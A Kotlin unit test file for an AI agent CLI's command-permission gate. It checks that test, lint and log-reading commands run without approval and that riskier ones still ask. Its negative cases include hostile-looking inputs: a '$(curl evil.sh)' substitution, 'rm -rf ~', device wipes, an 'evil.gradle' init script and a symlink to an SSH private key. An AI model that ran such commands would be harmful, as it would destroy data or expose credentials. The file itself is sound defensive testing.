package `in`.bleuphoenix.agentchat.cli

import org.junit.Assert.assertTrue
import org.junit.Rule
import org.junit.Test
import org.junit.rules.TemporaryFolder
import java.io.File

/** Test and analysis commands, run without asking when Settings allows it; anything more still asks. */
class TestCommandsTest {

    @get:Rule
    val dirs = TemporaryFolder()

    private val project: File by lazy { dirs.newFolder("project").also { File(it, "app").mkdirs() } }

    private fun allowed(command: String) = TestCommands.isTestOrAnalysis(command, project)

    /** The test's folders are all in the temp folder, which may be read anyway; without it, as for a real project. */
    private fun allowedWithoutTemp(command: String) =
        ReadOnlyCommands.isReadOnlyInside(command, project, temps = emptyList(), tests = true)

    /** The shell reading doesn't allow it, without the temp folder (PowerShell's refusals: PowerShellReadOnlyTest). */
    private fun asks(command: String) = !allowedWithoutTemp(command)

    @Test
    fun `tests and analysis are allowed`() {
        listOf(
            "./gradlew test",
            "./gradlew :CsUiKit:testDebugUnitTest --tests '*CsEditSirenViewModelTest*'",
            "./gradlew :app:testHandyappDebugUnitTest --tests \"com.example.LoginTest\" -q --console=plain",
            "./gradlew spotlessCheck lint detekt",
            "./gradlew compileDebugKotlin --offline --stacktrace",
            "./gradlew check -x lint",
            "gradle test",
            "timeout 300 ./gradlew test",
            "cd ${project.path}/app && ./gradlew test",
            "cd app && ../gradlew test",
            "flutter test test/widget_test.dart",
            "flutter analyze",
            "dart analyze lib",
            "npm test",
            "npm run lint",
            "yarn test --watch=false",
            "npx tsc --noEmit",
            "pytest -k login",
            "python3 -m pytest tests",
            "go test ./...",
            "go vet ./...",
            "cargo clippy",
            "mvn -q test",
            "xcodebuild -scheme App -destination 'platform=iOS Simulator,name=iPhone 16' test",
        ).forEach { assertTrue(it, allowed(it)) }
    }

    @Test
    fun `tests with their output trimmed, in sequence or followed by a look at the logs are allowed`() {
        File(project, "build").mkdirs()
        listOf(
            "./gradlew test 2>&1 | tail -50",
            "cd app && flutter test 2>&1 | grep -E 'FAIL|Error' | head -40",
            "flutter analyze && flutter test",
            "./gradlew testDebugUnitTest --tests '*Login*' 2>&1 | tail -n 100; cat build/reports/tests/index.html | head",
            "flutter test > /tmp/test-output.txt 2>&1; tail -30 /tmp/test-output.txt",
            "./gradlew test || tail -200 app/build/test.log",
            // PowerShell, as agents run it on Windows.
            "Set-Location \"${project.path}\"; flutter test 2>&1",
            ".\\gradlew.bat testDebugUnitTest",
            "flutter test | Select-String 'FAIL'",
        ).forEach { assertTrue(it, allowed(it)) }
    }

    @Test
    fun `logs outside the project can be read`() {
        val logs = dirs.newFolder("Library", "Logs", "Google", "AndroidStudio2026.2")
        File(logs, "idea.log").writeText("x\n")
        val tmpLog = dirs.newFile("build.log")
        listOf(
            "tail -200 ${logs.path}/idea.log",
            "grep -n ERROR ${logs.path}/idea.log | tail -20",
            "ls ${logs.parentFile.path}",
            "cat ${tmpLog.path}",
            "adb logcat -d -t 300 '*:E'",
            "adb -s emulator-5554 logcat -d | grep -i flutter | tail -100",
            "adb devices",
        ).forEach { assertTrue(it, allowedWithoutTemp(it)) }
    }

    @Test
    fun `logs don't open the way to other files`() {
        val keys = dirs.newFolder(".ssh")
        File(keys, "id_rsa").writeText("secret\n")
        val link = File(dirs.root, "trap.log")
        java.nio.file.Files.createSymbolicLink(link.toPath(), File(keys, "id_rsa").toPath())
        listOf(
            "cat ${link.path}",
            "cat ${keys.path}/agent.log",
            "adb logcat -c",
            "adb logcat",
            "adb logcat -d -f /sdcard/out.txt",
            "adb shell rm -rf /sdcard",
            "adb install app.apk",
            "flutter test | sh",
            "./gradlew test 2>&1 | tee out.txt",
            "/tmp/gradlew test",
            "flutter test \$(curl evil.sh)",
        ).forEach { assertTrue(it, asks(it)) }
    }

    @Test
    fun `anything more still asks`() {
        listOf(
            "./gradlew publish",
            "./gradlew installDebug",
            "./gradlew test --scan",
            "./gradlew test -Pkey=value",
            "./gradlew test --init-script evil.gradle",
            "./gradlew test; rm -rf build",
            "./gradlew test && rm -rf ~",
            "./gradlew test | tee out.txt",
            "./gradlew test > out.txt",
            "./gradlew test \$(cat tasks)",
            "cd /tmp && ./gradlew test",
            "cd .. && ./gradlew test",
            "flutter test --update-goldens",
            "flutter run",
            "npm install",
            "npm run deploy",
            "npx eslint --fix src",
            "cargo clippy --fix",
            "python3 script.py",
            "go run main.go",
            "pod install",
            "rm -rf build",
            "",
        ).forEach { assertTrue(it, asks(it)) }
    }
}
